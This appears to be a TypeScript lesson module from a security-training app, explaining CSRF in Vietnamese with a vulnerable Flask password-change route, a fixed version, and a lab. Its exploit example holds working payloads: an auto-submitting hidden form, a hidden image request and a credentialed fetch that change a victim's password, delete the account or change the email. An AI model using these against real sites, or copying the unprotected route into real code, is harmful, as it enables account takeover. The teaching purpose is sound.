import { VulnModule } from "../vulnerabilities";

export const csrf: VulnModule = {
  id: "csrf",
  title: "Cross-Site Request Forgery (CSRF)",
  icon: "Repeat",
  category: "Session Management",
  severity: "High",
  owaspRef: "A01:2021 - Broken Access Control",
  description:
    "CSRF buộc người dùng đã xác thực thực hiện hành động không mong muốn trên ứng dụng web. Attacker tạo một trang web/email chứa request giả mạo.",
  howItWorks: `1. Victim đăng nhập vào bank.com (có session cookie)
2. Victim truy cập trang web của attacker
3. Trang attacker chứa: <img src="http://bank.com/transfer?to=attacker&amount=1000">
4. Browser tự động gửi request KÈM session cookie
5. Bank.com thực hiện chuyển tiền vì request hợp lệ (có cookie)`,
  impact: [
    "Thay đổi email/password tài khoản",
    "Chuyển tiền trái phép",
    "Thay đổi cài đặt tài khoản",
    "Thực hiện mua hàng",
    "Xóa dữ liệu",
  ],
  prevention: [
    "CSRF Tokens (synchronizer token pattern)",
    "SameSite Cookie attribute",
    "Double Submit Cookie",
    "Custom request headers",
    "Re-authentication cho sensitive actions",
  ],
  examples: [
    {
      title: "Password Change Form",
      vulnerableCode: `@app.route('/change-password', methods=['POST'])
@login_required
def change_password():
    # ❌ No CSRF token verification
    new_password = request.form['new_password']
    user = get_current_user()
    user.password = hash_password(new_password)
    db.commit()
    return 'Password changed!'

# Template (no CSRF token):
# <form method="POST" action="/change-password">
#   <input name="new_password" type="password">
#   <button>Change</button>
# </form>`,
      secureCode: `from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)

@app.route('/change-password', methods=['POST'])
@login_required
def change_password():
    # ✅ CSRF token auto-verified by Flask-WTF
    new_password = request.form['new_password']
    old_password = request.form['old_password']
    
    user = get_current_user()
    # ✅ Verify old password
    if not check_password_hash(user.password, old_password):
        return 'Invalid current password', 403
    
    user.password = hash_password(new_password)
    db.commit()
    return 'Password changed!'

# Template (with CSRF token):
# <form method="POST" action="/change-password">
#   {{ csrf_token() }}
#   <input name="old_password" type="password">
#   <input name="new_password" type="password">
#   <button>Change</button>
# </form>

# Set SameSite cookie
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'`,
      explanation:
        "CSRF token là một giá trị ngẫu nhiên, duy nhất cho mỗi session, được nhúng trong form. Server kiểm tra token này với mỗi request.",
      exploitExample: `<!-- Attacker's page: evil.html -->
<html>
<body>
<h1>You won a prize! Click here!</h1>

<!-- Hidden form auto-submit -->
<form id="csrf-form" action="http://target.com/change-password" method="POST">
  <input type="hidden" name="new_password" value="hacked123">
</form>

<script>
  document.getElementById('csrf-form').submit();
</script>

</body>
</html>

<!-- Hoặc dùng Image tag (GET request) -->
<img src="http://target.com/delete-account?confirm=yes" style="display:none">

<!-- Ajax-based CSRF -->
<script>
fetch('http://target.com/api/change-email', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
</script>`,
    },
  ],
  relatedTools: ["Burp Suite", "OWASP ZAP", "Browser DevTools"],
  labs: [
    {
      id: "csrf-lab-1",
      title: "CSRF Lab 1: Password Change",
      difficulty: "Intermediate",
      category: "CSRF",
      description: "Tạo trang HTML độc hại để thay đổi password của victim.",
      objective: "Craft CSRF attack để đổi password victim mà họ không biết.",
      hints: [
        "Tạo file HTML với hidden form",
        "Form action trỏ đến change-password endpoint",
        "Sử dụng JavaScript auto-submit",
      ],
      solution: `Tạo file evil.html với hidden form tự động submit đến endpoint change-password.`,
      tools: ["Browser", "Text Editor"],
      steps: [
        "Phân tích form change-password (action, method, params)",
        "Tạo HTML page với hidden form copy parameters",
        "Thêm JavaScript auto-submit",
        "Host trên web server",
        "Lừa victim truy cập trang này",
      ],
    },
  ],
  references: [
    {
      title: "OWASP CSRF",
      url: "https://owasp.org/www-community/attacks/csrf",
    },
    {
      title: "PortSwigger CSRF",
      url: "https://portswigger.net/web-security/csrf",
    },
  ],
};
